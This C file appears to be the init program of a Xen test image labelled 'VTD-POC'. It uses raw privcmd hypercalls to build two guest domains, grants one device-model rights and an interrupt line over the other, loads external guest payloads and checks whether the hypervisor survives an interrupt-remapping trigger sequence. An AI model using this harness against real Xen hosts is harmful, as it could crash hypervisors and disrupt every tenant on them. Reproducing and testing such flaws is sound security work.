#include <sys/reboot.h>
#include <sys/sysmacros.h>
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/mount.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <unistd.h>

#include <xen/xen.h>
#include <xen/domctl.h>
#include <xen/memory.h>
#include <xen/physdev.h>
#include <xen/hvm/save.h>
#include <xen/sys/privcmd.h>

static int pfd = -1;

static long priv_hcall(unsigned long op, uint64_t a0, uint64_t a1, uint64_t a2, uint64_t a3, uint64_t a4)
{
    privcmd_hypercall_t hc = {
        .op = op,
        .arg = { a0, a1, a2, a3, a4 }
    };
    long rc = ioctl(pfd, IOCTL_PRIVCMD_HYPERCALL, &hc);
    if (rc < 0)
        return -errno;
    return rc;
}

static int do_domctl(struct xen_domctl *dc)
{
    dc->interface_version = XEN_DOMCTL_INTERFACE_VERSION;
    long rc = priv_hcall(__HYPERVISOR_domctl, (uint64_t)(uintptr_t)dc, 0, 0, 0, 0);
    return (int)rc;
}

static int load_file(const char *path, void **buf_out, size_t *len_out)
{
    int fd = open(path, O_RDONLY);
    if (fd < 0)
        return -1;
    struct stat st;
    if (fstat(fd, &st) < 0) { close(fd); return -1; }
    void *buf = malloc((size_t)st.st_size);
    if (!buf) { close(fd); return -1; }
    size_t off = 0;
    while (off < (size_t)st.st_size) {
        ssize_t n = read(fd, (char *)buf + off, (size_t)st.st_size - off);
        if (n <= 0) { free(buf); close(fd); return -1; }
        off += (size_t)n;
    }
    close(fd);
    *buf_out = buf;
    *len_out = (size_t)st.st_size;
    return 0;
}

static int populate_pages(domid_t dom, xen_pfn_t start_pfn, size_t npages)
{
    xen_pfn_t pfns[32];
    for (size_t i = 0; i < npages; i++)
        pfns[i] = start_pfn + i;
    struct xen_memory_reservation res;
    memset(&res, 0, sizeof(res));
    set_xen_guest_handle(res.extent_start, pfns);
    res.nr_extents = npages;
    res.extent_order = 0;
    res.mem_flags = 0;
    res.domid = dom;
    long rc = priv_hcall(__HYPERVISOR_memory_op, XENMEM_populate_physmap, (uint64_t)(uintptr_t)&res, 0, 0, 0);
    if (rc != (long)npages) {
        printf("[dom0] populate_physmap(dom=%u) rc=%ld (expected %zu)\n", dom, rc, npages);
        return -1;
    }
    return 0;
}

static void *map_guest_pages(domid_t dom, xen_pfn_t start_pfn, size_t npages)
{
    void *va = mmap(NULL, npages * 4096, PROT_READ | PROT_WRITE, MAP_SHARED, pfd, 0);
    if (va == MAP_FAILED) {
        perror("mmap privcmd");
        return NULL;
    }
    xen_pfn_t pfns[32];
    int errs[32];
    for (size_t i = 0; i < npages; i++) {
        pfns[i] = start_pfn + i;
        errs[i] = 0;
    }
    privcmd_mmapbatch_v2_t mb = {
        .num = (unsigned int)npages,
        .dom = dom,
        .addr = (uint64_t)(uintptr_t)va,
        .arr = pfns,
        .err = errs
    };
    if (ioctl(pfd, IOCTL_PRIVCMD_MMAPBATCH_V2, &mb) < 0) {
        perror("IOCTL_PRIVCMD_MMAPBATCH_V2");
        return NULL;
    }
    for (size_t i = 0; i < npages; i++) {
        if (errs[i]) {
            printf("[dom0] mmapbatch err[%zu]=%d\n", i, errs[i]);
            return NULL;
        }
    }
    return va;
}

static int setup_hvm_64bit(domid_t dom, uint64_t rip, uint64_t rsp)
{
    struct xen_domctl dc;
    memset(&dc, 0, sizeof(dc));
    dc.cmd = XEN_DOMCTL_gethvmcontext;
    dc.domain = dom;
    int rc = do_domctl(&dc);
    if (rc < 0) {
        printf("[dom0] gethvmcontext(size) dom=%u rc=%d\n", dom, rc);
        return rc;
    }
    uint32_t sz = dc.u.hvmcontext.size;
    uint8_t *buf = calloc(1, sz + sizeof(struct hvm_save_descriptor) + sizeof(struct hvm_hw_cpu) + 32);
    set_xen_guest_handle(dc.u.hvmcontext.buffer, buf);
    rc = do_domctl(&dc);
    if (rc < 0) {
        printf("[dom0] gethvmcontext(data) dom=%u rc=%d\n", dom, rc);
        free(buf);
        return rc;
    }
    uint32_t used = dc.u.hvmcontext.size;
    if (used < sizeof(struct hvm_save_descriptor)) {
        free(buf);
        return -1;
    }
    /* Overwrite trailing END descriptor with CPU + END */
    uint32_t pos = used - sizeof(struct hvm_save_descriptor);
    struct hvm_save_descriptor *d_end = (struct hvm_save_descriptor *)(buf + pos);
    if (d_end->typecode != HVM_SAVE_CODE(END)) {
        printf("[dom0] unexpected last typecode=%u\n", d_end->typecode);
        free(buf);
        return -1;
    }
    struct hvm_save_descriptor desc_cpu = {
        .typecode = HVM_SAVE_CODE(CPU),
        .instance = 0,
        .length = sizeof(struct hvm_hw_cpu)
    };
    struct hvm_hw_cpu cpu;
    memset(&cpu, 0, sizeof(cpu));
    cpu.rip = rip;
    cpu.rsp = rsp;
    cpu.rflags = 0x2;
    cpu.cr0 = 0x80000033ULL; /* PG | ET | MP | PE */
    cpu.cr3 = 0x10000ULL;    /* PML4 */
    cpu.cr4 = 0x20ULL;       /* PAE */
    cpu.msr_efer = 0x500ULL; /* LMA | LME */
    cpu.dr7 = 0x400ULL;
    cpu.cs_sel = 0x08;
    cpu.cs_limit = 0xffffffffU;
    cpu.cs_arbytes = 0xa9b;
    cpu.ds_sel = cpu.es_sel = cpu.fs_sel = cpu.gs_sel = cpu.ss_sel = 0x10;
    cpu.ds_limit = cpu.es_limit = cpu.fs_limit = cpu.gs_limit = cpu.ss_limit = 0xffffffffU;
    cpu.ds_arbytes = cpu.es_arbytes = cpu.fs_arbytes = cpu.gs_arbytes = cpu.ss_arbytes = 0xc93;
    cpu.tr_sel = 0x18;
    cpu.tr_limit = 0x67;
    cpu.tr_arbytes = 0x8b;
    cpu.ldtr_arbytes = 0;

    memcpy(buf + pos, &desc_cpu, sizeof(desc_cpu));
    pos += sizeof(desc_cpu);
    memcpy(buf + pos, &cpu, sizeof(cpu));
    pos += sizeof(cpu);
    struct hvm_save_descriptor end_rec = { .typecode = HVM_SAVE_CODE(END), .instance = 0, .length = 0 };
    memcpy(buf + pos, &end_rec, sizeof(end_rec));
    pos += sizeof(end_rec);

    memset(&dc, 0, sizeof(dc));
    dc.cmd = XEN_DOMCTL_sethvmcontext;
    dc.domain = dom;
    dc.u.hvmcontext.size = pos;
    set_xen_guest_handle(dc.u.hvmcontext.buffer, buf);
    rc = do_domctl(&dc);
    free(buf);
    printf("[dom0] sethvmcontext dom=%u rc=%d\n", dom, rc);
    return rc;
}

static int create_hvm(domid_t req_dom, uint32_t flags, uint32_t emu_flags, domid_t *out_dom)
{
    struct xen_domctl dc;
    memset(&dc, 0, sizeof(dc));
    dc.cmd = XEN_DOMCTL_createdomain;
    dc.domain = req_dom;
    dc.u.createdomain.flags = flags;
    dc.u.createdomain.max_vcpus = 1;
    dc.u.createdomain.max_evtchn_port = 1023;
    dc.u.createdomain.max_grant_frames = 32;
    dc.u.createdomain.max_maptrack_frames = 1024;
    dc.u.createdomain.grant_opts = XEN_DOMCTL_GRANT_version(1);
    dc.u.createdomain.arch.emulation_flags = emu_flags;
    int rc = do_domctl(&dc);
    printf("[dom0] createdomain(flags=%#x emu=%#x) -> rc=%d dom=%u\n", flags, emu_flags, rc, dc.domain);
    if (rc < 0)
        return rc;
    *out_dom = dc.domain;

    memset(&dc, 0, sizeof(dc));
    dc.cmd = XEN_DOMCTL_max_mem;
    dc.domain = *out_dom;
    dc.u.max_mem.max_memkb = 4096;
    rc = do_domctl(&dc);
    printf("[dom0] max_mem(dom=%u) -> rc=%d\n", *out_dom, rc);
    if (rc < 0) return rc;

    memset(&dc, 0, sizeof(dc));
    dc.cmd = XEN_DOMCTL_max_vcpus;
    dc.domain = *out_dom;
    dc.u.max_vcpus.max = 1;
    rc = do_domctl(&dc);
    printf("[dom0] max_vcpus(dom=%u) -> rc=%d\n", *out_dom, rc);
    if (rc < 0) return rc;

    if (populate_pages(*out_dom, 0x10, 8) < 0)
        return -1;

    memset(&dc, 0, sizeof(dc));
    dc.cmd = XEN_DOMCTL_hypercall_init;
    dc.domain = *out_dom;
    dc.u.hypercall_init.gmfn = 0x15;
    rc = do_domctl(&dc);
    printf("[dom0] hypercall_init(dom=%u) -> rc=%d\n", *out_dom, rc);
    if (rc < 0) return rc;

    return 0;
}

static void write_pagetables_and_code(uint8_t *base, const void *code, size_t code_len)
{
    memset(base, 0, 5 * 4096);
    memset(base + 6 * 4096, 0, 2 * 4096);
    uint64_t *pml4 = (uint64_t *)(base + 0x0000); /* GPA 0x10000 */
    uint64_t *pdpt = (uint64_t *)(base + 0x1000); /* GPA 0x11000 */
    uint64_t *pd   = (uint64_t *)(base + 0x2000); /* GPA 0x12000 */
    pml4[0] = 0x11003ULL;
    pdpt[0] = 0x12003ULL;
    pd[0]   = 0x00083ULL; /* 2 MiB identity page 0..2 MiB */
    memcpy(base + 0x3000, code, code_len); /* GPA 0x13000 */
}

int main(void)
{
    mkdir("/proc", 0755);
    mkdir("/sys", 0755);
    mkdir("/dev", 0755);
    mount("proc", "/proc", "proc", 0, NULL);
    mount("sysfs", "/sys", "sysfs", 0, NULL);
    mount("devtmpfs", "/dev", "devtmpfs", 0, NULL);

    int cfd = open("/dev/hvc0", O_RDWR);
    if (cfd < 0) cfd = open("/dev/console", O_RDWR);
    if (cfd >= 0) {
        dup2(cfd, 0);
        dup2(cfd, 1);
        dup2(cfd, 2);
        if (cfd > 2) close(cfd);
    }
    int kfd = open("/dev/kmsg", O_WRONLY);
    if (kfd >= 0) { dprintf(kfd, "<3>VTD-POC: init alive\n"); close(kfd); }
    setvbuf(stdout, NULL, _IONBF, 0);
    setvbuf(stderr, NULL, _IONBF, 0);

    printf("\n=== [VTD-POC] init started ===\n");

    void *kmod = NULL;
    size_t klen = 0;
    if (load_file("/xen-privcmd.ko", &kmod, &klen) < 0) {
        perror("load /xen-privcmd.ko");
        return 1;
    }
    if (syscall(SYS_init_module, kmod, klen, "") != 0 && errno != EEXIST) {
        perror("init_module(xen-privcmd)");
        return 1;
    }
    free(kmod);

    pfd = open("/dev/xen/privcmd", O_RDWR);
    if (pfd < 0) {
        mkdir("/dev/xen", 0755);
        mknod("/dev/xen/privcmd", S_IFCHR | 0600, makedev(10, 127));
        pfd = open("/dev/xen/privcmd", O_RDWR);
    }
    if (pfd < 0) {
        perror("open /dev/xen/privcmd");
        return 1;
    }

    void *dm_bin = NULL, *hvm_bin = NULL;
    size_t dm_len = 0, hvm_len = 0;
    if (load_file("/guest_dm.bin", &dm_bin, &dm_len) < 0 ||
        load_file("/guest_hvm.bin", &hvm_bin, &hvm_len) < 0) {
        perror("load guest bins");
        return 1;
    }

    domid_t d_hvm = 0, d_dm = 0;
    uint32_t hvm_emu = XEN_X86_EMU_ALL & ~(XEN_X86_EMU_VPCI | XEN_X86_EMU_USE_PIRQ);
    if (create_hvm(1, XEN_DOMCTL_CDF_hvm | XEN_DOMCTL_CDF_hap | XEN_DOMCTL_CDF_iommu, hvm_emu, &d_hvm) < 0) {
        printf("[dom0] failed to create d_hvm\n");
        return 1;
    }
    if (create_hvm(2, XEN_DOMCTL_CDF_hvm | XEN_DOMCTL_CDF_hap, XEN_X86_EMU_LAPIC, &d_dm) < 0) {
        printf("[dom0] failed to create d_dm\n");
        return 1;
    }
    printf("[dom0] created d_hvm=%u (CDF_iommu) and d_dm=%u (unprivileged PVH)\n", d_hvm, d_dm);

    struct xen_domctl dc;
    memset(&dc, 0, sizeof(dc));
    dc.cmd = XEN_DOMCTL_set_target;
    dc.domain = d_dm;
    dc.u.set_target.target = d_hvm;
    printf("[dom0] set_target(d_dm=%u -> d_hvm=%u) rc=%d\n", d_dm, d_hvm, do_domctl(&dc));

    memset(&dc, 0, sizeof(dc));
    dc.cmd = XEN_DOMCTL_gsi_permission;
    dc.domain = d_dm;
    dc.u.gsi_permission.gsi = 11;
    dc.u.gsi_permission.flags = XEN_DOMCTL_GSI_GRANT;
    printf("[dom0] gsi_permission(d_dm=%u, gsi=11) rc=%d\n", d_dm, do_domctl(&dc));

    struct physdev_map_pirq mpirq;
    memset(&mpirq, 0, sizeof(mpirq));
    mpirq.domid = d_hvm;
    mpirq.type = MAP_PIRQ_TYPE_GSI;
    mpirq.index = 11;
    mpirq.pirq = 11;
    long mrc = priv_hcall(__HYPERVISOR_physdev_op, PHYSDEVOP_map_pirq, (uint64_t)(uintptr_t)&mpirq, 0, 0, 0);
    printf("[dom0] map_pirq(d_hvm=%u, gsi=11, pirq=11) rc=%ld pirq=%d\n", d_hvm, mrc, mpirq.pirq);

    uint8_t *dm_mem = map_guest_pages(d_dm, 0x10, 8);
    uint8_t *hvm_mem = map_guest_pages(d_hvm, 0x10, 8);
    if (!dm_mem || !hvm_mem)
        return 1;

    write_pagetables_and_code(dm_mem, dm_bin, dm_len);
    write_pagetables_and_code(hvm_mem, hvm_bin, hvm_len);

    volatile int64_t *dm_shared = (volatile int64_t *)(dm_mem + 0x4000);
    dm_shared[0] = -999;
    dm_shared[1] = -999;
    dm_shared[2] = 0;
    dm_shared[3] = d_hvm;

    volatile uint64_t *hvm_shared = (volatile uint64_t *)(hvm_mem + 0x4000);
    hvm_shared[0] = 0;

    if (setup_hvm_64bit(d_dm, 0x13000ULL, 0x17ff0ULL) < 0 ||
        setup_hvm_64bit(d_hvm, 0x13000ULL, 0x17ff0ULL) < 0)
        return 1;

    memset(&dc, 0, sizeof(dc));
    dc.cmd = XEN_DOMCTL_unpausedomain;
    dc.domain = d_dm;
    printf("[dom0] unpausing d_dm=%u -> rc=%d\n", d_dm, do_domctl(&dc));

    for (int i = 0; i < 500; i++) {
        if (dm_shared[2] == 1)
            break;
        usleep(10000);
    }
    printf("[dom0] d_dm finished: done=%lld bind_pt_irq(dev=127,intx=3)=%lld dm_op(link=2->isa_irq=11)=%lld\n",
           (long long)dm_shared[2], (long long)dm_shared[1], (long long)dm_shared[0]);

    memset(&dc, 0, sizeof(dc));
    dc.cmd = XEN_DOMCTL_unpausedomain;
    dc.domain = d_hvm;
    printf("[dom0] unpausing d_hvm=%u (runs outb 0xa0, 0x63 twice) -> rc=%d\n", d_hvm, do_domctl(&dc));

    for (int i = 0; i < 200; i++) {
        if (hvm_shared[0] == 3)
            break;
        usleep(10000);
    }
    printf("[dom0] d_hvm survived: stage=%llu (3 = completed both EOIs cleanly)\n",
           (unsigned long long)hvm_shared[0]);

    printf("=== [VTD-POC] completed without hypervisor crash ===\n");
    fflush(stdout);
    sync();
    reboot(RB_POWER_OFF);
    return 0;
}
